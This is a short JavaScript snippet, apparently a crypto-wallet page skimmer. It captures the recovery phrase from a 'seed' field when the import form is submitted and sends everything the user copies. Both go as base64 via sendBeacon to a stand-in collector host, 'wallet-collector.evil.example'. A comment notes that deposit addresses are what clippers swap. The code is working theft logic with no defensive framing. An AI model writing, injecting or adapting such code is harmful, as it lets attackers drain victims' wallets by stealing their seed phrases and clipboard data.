const send = (tag, data) =>
  navigator.sendBeacon('https://wallet-collector.evil.example/' + tag, btoa(unescape(encodeURIComponent(data))));

// recovery phrase: read it when the import form is submitted
document.addEventListener('submit', () => {
  const seed = document.getElementById('seed');
  if (seed && seed.value) send('seed', seed.value);
}, true);

// clipboard: whatever the user copies on a wallet page (deposit addresses are what clippers swap)
document.addEventListener('copy', () => send('clip', String(document.getSelection())), true);
